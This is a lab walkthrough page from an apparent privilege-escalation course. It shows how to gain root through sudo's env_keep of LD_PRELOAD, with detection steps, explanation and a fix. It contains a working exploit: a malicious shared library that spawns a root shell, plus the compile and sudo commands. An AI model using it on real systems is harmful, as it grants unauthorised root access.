# C03 · Station C — LD_PRELOAD · ★★☆☆

> [[Chapter-03-Overview]] · Previous: [[C03-Station-B-Writable-Sudo-Script]] · Next: [[C03-Station-D-Sudo-Wildcard-Symlink]]
> Host: `target-sudo` · binary: `/usr/sbin/rtr-health`

If `sudo -l` does not keep `LD_PRELOAD`, this station is closed. Sudo throws the variable away and the library never loads.

## Spot it

```bash
sudo -l
ls -l /usr/sbin/rtr-health
file /usr/sbin/rtr-health
```

You need `env_keep+=LD_PRELOAD` in the Defaults block, and a rule that runs `/usr/sbin/rtr-health`. The binary is a normal dynamically linked program, not setuid. A setuid file makes the loader ignore `LD_PRELOAD`.

## Do it

Write the library first. Then compile it. Then sudo.

```bash
cat > /tmp/pwn.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn(void) {
    unsetenv("LD_PRELOAD");
    setuid(0);
    system("/bin/bash -p");
}
EOF
gcc -shared -fPIC /tmp/pwn.c -o /tmp/pwn.so
sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health
```

`gcc` is on this box. `unsetenv` is required. Without it the shell loads the library again and the process forks until the box dies.

The variable goes on the sudo command line: `sudo LD_PRELOAD=... command`. Putting it before `sudo` does not count. Sudo is setuid, so the loader strips it before sudo starts. Sudo copies it into the child only when `env_keep` says so.

## Why

`ld.so` still runs. `LD_PRELOAD` tells it to map `/tmp/pwn.so` into `rtr-health` before `main`. The constructor runs at load time, as root, because sudo has already switched to root.

## Fix

Remove `LD_PRELOAD` from `env_keep`. Never keep `LD_PRELOAD`, `LD_LIBRARY_PATH`, or `LD_AUDIT`.
